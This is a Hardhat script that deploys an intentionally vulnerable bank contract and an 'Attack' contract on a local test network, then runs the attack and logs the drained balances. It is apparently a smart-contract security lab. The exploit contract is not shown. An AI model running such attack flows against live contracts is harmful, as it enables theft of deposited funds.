import hrp from "hardhat";
import VulnerableBankModule from "../ignition/modules/VulnerableBank.js";

const { network } = hrp;

async function main() {
    const { ethers, ignition } = await (network as any).connect({
        network: "hardhatOp",
        chainType: "op",
    });

    console.log("Starting session in hardhatOp network...");

    const { vulnerableBank } = await ignition.deploy(VulnerableBankModule);
    const bankAddress = await vulnerableBank.getAddress();

    console.log(`VulnerableBank deployed at: ${bankAddress}`);

    const [owner] = await ethers.getSigners();

    // Owner deposits 10 ETH to bank
    await vulnerableBank.connect(owner).deposit({ value: ethers.parseEther("10") });
    console.log("Owner deposited 10 ETH");

    const initialBankBalance = await vulnerableBank.getBalance();
    console.log(`Initial bank balance: ${ethers.formatEther(initialBankBalance)} ETH`);

    // Deploy Attack contract
    const AttackFactory = await ethers.getContractFactory("Attack");
    const attack = await AttackFactory.deploy(bankAddress);
    await attack.waitForDeployment(); // Fixed for ethers v6
    console.log(`Attack contract deployed at: ${await attack.getAddress()}`); // Use getAddress() for consistency

    // Execute attack with 1 ETH
    const tx = await attack.connect(owner).attack({ value: ethers.parseEther("1") });
    await tx.wait();
    console.log(`Attack tx hash: ${tx.hash}`);

    const finalBankBalance = await vulnerableBank.getBalance();
    console.log(`Final bank balance: ${ethers.formatEther(finalBankBalance)} ETH`);

    const attackBalance = await ethers.provider.getBalance(await attack.getAddress());
    console.log(`Attack contract balance: ${ethers.formatEther(attackBalance)} ETH`);

    console.log("--- Exploit completed ---");
}

main().catch((error) => {
    console.error("Error executing script:", error);
    process.exitCode = 1;
});